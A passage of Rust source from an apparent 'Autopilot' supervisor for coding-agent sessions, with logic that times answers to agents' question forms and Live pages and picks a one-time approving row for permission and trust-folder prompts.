            PromptAct::Wait => wait(),
            act => decision("approval", saw, act),
        };
    }

    // Ghostex question forms and Live pages the agent printed in its chat (configured separately).
    if open_forms > 0 {
        if (!config.answer_questions && !config.answer_live_pages) || config.tier == Tier::Heal {
            return wait();
        }
        let (form_count, page_count) =
            crate::voice_agent::question_forms::open_question_counts(state, &key.0, &key.1);
        let want_forms = form_count > 0 && config.answer_questions;
        let want_pages = page_count > 0 && config.answer_live_pages;
        if !want_forms && !want_pages {
            return wait();
        }
        let live_page_wait = crate::coordinators::test_scaled(
            config.answer_live_pages_after_minutes as i64 * 60_000,
        );
        let forms_due = want_forms && waited >= question_wait;
        let pages_due = want_pages && waited >= live_page_wait;
        if !forms_due && !pages_due {
            let remaining = [
                want_forms.then_some(question_wait - waited),
                want_pages.then_some(live_page_wait - waited),
            ]
            .into_iter()
            .flatten()
            .min()
            .unwrap_or(0);
            return hold(remaining);
        }
        let more_after_ms = [
            (want_forms && !forms_due).then_some(question_wait - waited),
            (want_pages && !pages_due).then_some(live_page_wait - waited),
        ]
        .into_iter()
        .flatten()
        .min();
        let (wait_minutes, live_page_only) = if pages_due && !forms_due {
            (config.answer_live_pages_after_minutes, true)
        } else {
            (config.answer_after_minutes, false)
        };
        memory.why = Some(question_why_for(wait_minutes, live_page_only));
        let due_count =
            (if forms_due { form_count } else { 0 }) + (if pages_due { page_count } else { 0 });
        let subject = if pages_due && !forms_due {
            if due_count == 1 {
                "a Live page".to_string()
            } else {
                format!("{due_count} Live pages")
            }
        } else if due_count == 1 {
            "a question".to_string()
        } else {
            format!("{due_count} questions")
        };
        return decision(
            "question",
            format!(
                "Its chat asks {subject}{}.",
                unanswered_for_minutes(wait_minutes)
            ),
            PromptAct::Forms {
                forms: forms_due,
                live_pages: pages_due,
                more_after_ms,
            },
        );
    }
    None
}

/// Whether `session` is a Native chat that runs Claude Code itself, by the family its Native
/// host recorded for it: a Native chat of another agent that only wears Claude's icon is not.
fn is_native_claude(session: &Value) -> bool {
    crate::acp::session_acp_family(session).as_deref() == Some("claude")
}

/// Whether `session` runs Antigravity.
fn is_antigravity(session: &Value) -> bool {
    crate::session_chat_options::session_chat_option_agent(
        crate::session_chat_follower::session_chat_agent_for_session(session).as_deref(),
    ) == Some(crate::session_chat_options::SessionChatOptionAgent::Antigravity)
}

/// Whether `session` runs OMP (its Pi transcript says so).
fn is_omp(session: &Value) -> bool {
    crate::session_chat_follower::session_chat_agent_for_session(session)
        .map(|agent| crate::session_chat_follower::omp_agent_for_pi_transcript(session, agent))
        .as_deref()
        == Some("omp")
}

/// The fingerprint of the prompt Autopilot just decided, to mark it done.
pub(super) fn current_fingerprint(memory: &PromptMemory) -> Option<String> {
    memory
        .seen
        .as_ref()
        .map(|(fingerprint, _)| fingerprint.clone())
}

/// A prompt's rows on screen, lowercased, with the index an answer names.
fn notice_rows(
    notice: &crate::session_chat_notice::SessionChatTerminalNotice,
) -> Vec<(usize, String)> {
    match &notice.dialog {
        Some(dialog) => dialog
            .rows
            .iter()
            .enumerate()
            .map(|(index, row)| (index, row.label.to_ascii_lowercase()))
            .collect(),
        None => notice
            .choices
            .iter()
            .map(|choice| (choice.index, choice.label.to_ascii_lowercase()))
            .collect(),
    }
}

/// The row that approves it once (Yes, Trust, Allow, Approve), never one that remembers it.
fn approving_row(labels: &[(usize, String)]) -> Option<usize> {
    labels
        .iter()
        .find(|(_, label)| {
            (label.starts_with("yes")
                || label.starts_with("trust")
                || label.starts_with("allow")
                || label.starts_with("approve"))
                && !contains_any(label, &["don't ask", "dont ask", "always", "remember"])
        })
        .or_else(|| labels.iter().find(|(_, label)| label.starts_with("yes")))
        .map(|(index, _)| *index)
}

/// `/api/answerSessionChatPrompt` params picking row `index` of the prompt the card showed.
fn answer_body(
    notice: &crate::session_chat_notice::SessionChatTerminalNotice,
    index: usize,
) -> Value {
    match &notice.dialog {
        Some(dialog) => {
            json!({ "kind": "terminalDialog", "choiceIndex": index, "dialogId": dialog.id })
        }
        None => {
            json!({ "kind": "terminalChoice", "choiceIndex": index, "noticeDetectedAt": notice.detected_at })
        }
    }
}

/// The answer that trusts the folder when the session shows its agent's "Trust this folder?"
/// (Claude's and Codex's alike), for the supervisor's own notes folder (autopilot_judge.rs).
pub(super) fn trust_folder_answer(
    state: &super::AppState,
    key: &crate::coordinators::SessionKey,
) -> Option<Value> {
    let notice =
        crate::session_chat_options::cached_session_chat_terminal_notice(state, &key.0, &key.1)
            .filter(|notice| notice.kind == "trustPrompt")?;
    approving_row(&notice_rows(&notice)).map(|index| answer_body(&notice, index))
}
